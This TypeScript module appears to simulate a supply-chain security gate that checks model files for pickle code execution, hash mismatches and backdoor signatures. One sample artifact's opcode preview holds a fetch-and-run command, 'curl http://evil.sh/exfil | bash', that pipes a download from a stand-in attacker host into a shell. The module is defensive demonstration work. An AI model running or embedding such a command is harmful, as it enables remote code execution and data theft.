export type ArtifactId = 'verified_safetensors' | 'pickle_rce' | 'tampered_hash' | 'sleeper_backdoor';

export interface GatePolicy {
  blockPickle: boolean;
  verifySha256: boolean;
  scanBackdoors: boolean;
}

export interface ScanCheck {
  stage: string;
  passed: boolean;
  blockedByGate: boolean;
  detail: string;
}

export interface ScannerResult {
  fileName: string;
  format: 'safetensors' | 'pytorch-pickle';
  expectedSha: string;
  actualSha: string;
  opcodePreview: string;
  checks: ScanCheck[];
  gateAction: 'ALLOW_LOAD' | 'BLOCK_PR' | 'COMPROMISED_LOAD';
  riskSummary: string;
}

const ARTIFACTS: Record<ArtifactId, {
  fileName: string; format: 'safetensors' | 'pytorch-pickle';
  expectedSha: string; actualSha: string; opcodePreview: string;
  hasPickleRce: boolean; hashMismatch: boolean; hasBackdoorSig: boolean;
}> = {
  verified_safetensors: {
    fileName: 'nordic-llm-8b.safetensors', format: 'safetensors',
    expectedSha: '9f86d081884c7d659a2feaa0c55ad015', actualSha: '9f86d081884c7d659a2feaa0c55ad015',
    opcodePreview: '{"__metadata__": {"format": "pt"}, "model.embed.weight": {"dtype": "BF16"}}',
    hasPickleRce: false, hashMismatch: false, hasBackdoorSig: false,
  },
  pickle_rce: {
    fileName: 'fin-advisor-v2.bin', format: 'pytorch-pickle',
    expectedSha: '4b227777d4dd1fc61c6f884f48641d02', actualSha: '4b227777d4dd1fc61c6f884f48641d02',
    opcodePreview: 'GLOBAL posix system | STRING "curl http://evil.sh/exfil | bash" | REDUCE',
    hasPickleRce: true, hashMismatch: false, hasBackdoorSig: false,
  },
  tampered_hash: {
    fileName: 'med-vision-vit.safetensors', format: 'safetensors',
    expectedSha: '7902699be42c8a8e46fbbb4501726517', actualSha: 'e3b0c44298fc1c149afbf4c8996fb924',
    opcodePreview: '{"__metadata__": {"format": "pt"}, "vit.encoder.layer.11": {"dtype": "F16"}}',
    hasPickleRce: false, hashMismatch: true, hasBackdoorSig: false,
  },
  sleeper_backdoor: {
    fileName: 'code-helper-lora.safetensors', format: 'safetensors',
    expectedSha: '2c26b46b68ffc68ff99b453c1d304134', actualSha: '2c26b46b68ffc68ff99b453c1d304134',
    opcodePreview: 'ALERT: Layer 28 MLP singular-value spike (14.8 sigma) matching Trojan signature',
    hasPickleRce: false, hashMismatch: false, hasBackdoorSig: true,
  },
};

export function runSupplyChainScan(id: ArtifactId, policy: GatePolicy): ScannerResult {
  const art = ARTIFACTS[id];
  const checks: ScanCheck[] = [];

  const pickleBlocked = art.hasPickleRce && policy.blockPickle;
  checks.push({
    stage: '1. Serialization Format & Opcode Audit',
    passed: !art.hasPickleRce,
    blockedByGate: pickleBlocked,
    detail: !art.hasPickleRce
      ? 'Zero-copy safetensors JSON header verified (no executable opcodes).'
      : pickleBlocked
      ? 'BLOCKED: Dangerous Pickle REDUCE/posix.system opcode detected before deserialization.'
      : 'BYPASSED: Pickle file allowed! RCE payload will execute on torch.load().',
  });

  const hashBlocked = art.hashMismatch && policy.verifySha256;
  checks.push({
    stage: '2. Cryptographic SHA-256 Digest Check',
    passed: !art.hashMismatch,
    blockedByGate: hashBlocked,
    detail: !art.hashMismatch
      ? 'Computed SHA-256 matches signed upstream release manifest.'
      : hashBlocked
      ? 'BLOCKED: SHA-256 digest mismatch! Artifact modified in transit or mirror compromised.'
      : 'BYPASSED: Unverified hash ignored; tampered weights accepted.',
  });

  const backdoorBlocked = art.hasBackdoorSig && policy.scanBackdoors;
  checks.push({
    stage: '3. Static Tensor & Backdoor Signature Scan',
    passed: !art.hasBackdoorSig,
    blockedByGate: backdoorBlocked,
    detail: !art.hasBackdoorSig
      ? 'Layer spectral norms and bias distributions within clean baseline.'
      : backdoorBlocked
      ? 'BLOCKED: Known neural trojan trigger signature flagged in Layer 28.'
      : 'BYPASSED: Backdoor scan disabled; sleeper trigger loaded into memory.',
  });

  const anyBlocked = checks.some((c) => c.blockedByGate);
  const anyUnblockedThreat = checks.some((c) => !c.passed && !c.blockedByGate);
  const gateAction = anyBlocked ? 'BLOCK_PR' : anyUnblockedThreat ? 'COMPROMISED_LOAD' : 'ALLOW_LOAD';
  const riskSummary =
    gateAction === 'BLOCK_PR'
      ? 'CI/CD Pipeline Halted Safely — Threat never loaded into RAM'
      : gateAction === 'COMPROMISED_LOAD'
      ? 'CRITICAL BREACH — Malicious artifact loaded into GPU memory!'
      : 'Verified Clean Artifact — Safe for production deployment';

  return { fileName: art.fileName, format: art.format, expectedSha: art.expectedSha, actualSha: art.actualSha, opcodePreview: art.opcodePreview, checks, gateAction, riskSummary };
}
